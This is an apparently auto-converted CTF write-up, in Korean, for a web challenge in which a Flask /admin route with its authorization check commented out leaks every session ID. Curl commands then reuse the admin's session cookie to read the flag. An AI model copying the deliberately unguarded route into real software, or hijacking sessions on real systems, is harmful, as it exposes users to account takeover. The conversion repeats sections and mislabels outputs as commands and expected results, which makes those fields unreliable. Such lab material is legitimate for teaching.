# session basic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-90EB8EC1B9217C4F`
> Repository: korkeep/CTF
> Original path: level1/session-basic/README.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/session-basic/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF
**Difficulty:** 

## Description

문제 설명: 로그인 시 서버 메모리의 session_storage 딕셔너리에 {session_id: username} 형태로 세션이 저장되고, 쿠키의 sessionid로 로그인 상태를 판별하는 웹 문제입니다. admin 계정은 비밀번호를 알 수 없고, 세션 ID도 브루트포싱이 불가능하도록 되어 있습니다.

## Concept

문제 설명: 로그인 시 서버 메모리의 session_storage 딕셔너리에 {session_id: username} 형태로 세션이 저장되고, 쿠키의 sessionid로 로그인 상태를 판별하는 웹 문제입니다. admin 계정은 비밀번호를 알 수 없고, 세션 ID도 브루트포싱이 불가능하도록 되어 있습니다.

## Objective

Reproduce the documented solution for session basic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 취약점: 인가 로직 누락 (Broken Access Control)
- 취약점: 인가 로직 누락 (Broken Access Control)** (command 2)
- Solve 😈
- Solve 😈 (command 2)

## Tools

curl, python

## Phases

### analysis: **취약점: 인가 로직 누락 (Broken Access Control)**

/admin 라우트는 원래 admin 권한을 검증한 뒤 접근을 제한해야 하지만, 개발자가 해당 검증 코드를 주석 처리한 채 배포했습니다. 그 결과 /admin에 접근하기만 하면 인증 없이 서버의 session_storage 전체가 그대로 노출됩니다. 서버 시작 시 admin의 session_id가 미리 session_storage에 저장되어 있으므로, /admin에서 이 딕셔너리를 그대로 읽으면 admin의 session_id를 비밀번호 없이, 브루트포싱 없이 즉시 획득할 수 있습니다.

```python
@app.route('/admin')
def admin():
    # developer's note: review below commented code and uncomment it (TODO)

    #session_id = request.cookies.get('sessionid', None)
    #username = session_storage[session_id]
    #if username != 'admin':
    #    return render_template('index.html')

    return session_storage
```

### analysis: **취약점: 인가 로직 누락 (Broken Access Control)** (command 2)

/admin 라우트는 원래 admin 권한을 검증한 뒤 접근을 제한해야 하지만, 개발자가 해당 검증 코드를 주석 처리한 채 배포했습니다. 그 결과 /admin에 접근하기만 하면 인증 없이 서버의 session_storage 전체가 그대로 노출됩니다. 서버 시작 시 admin의 session_id가 미리 session_storage에 저장되어 있으므로, /admin에서 이 딕셔너리를 그대로 읽으면 admin의 session_id를 비밀번호 없이, 브루트포싱 없이 즉시 획득할 수 있습니다.

```python
session_storage[os.urandom(32).hex()] = 'admin'
```

### exploitation: Solve 😈

1) /admin에 접속하여 session_storage 내용 확인 2) admin의 session_id를 쿠키로 설정 후 / 접속 결과:

```bash
curl http://host:port/admin
```

**Expected:** { "a1b2c3...": "guest", "f9e8d7...": "admin" }

### exploitation: Solve 😈 (command 2)

1) /admin에 접속하여 session_storage 내용 확인 2) admin의 session_id를 쿠키로 설정 후 / 접속 결과:

```bash
curl http://host:port/ --cookie "sessionid=f9e8d7..."
```

**Expected:** { "a1b2c3...": "guest", "f9e8d7...": "admin" }

### exploitation: Solve 😈 (command 3)

1) /admin에 접속하여 session_storage 내용 확인 2) admin의 session_id를 쿠키로 설정 후 / 접속 결과:

```bash
Hello admin, flag is <REDACTED_FLAG>
```

**Expected:** { "a1b2c3...": "guest", "f9e8d7...": "admin" }

## Source

- Repository: `korkeep/CTF`
- Path: `level1/session-basic/README.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/session-basic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
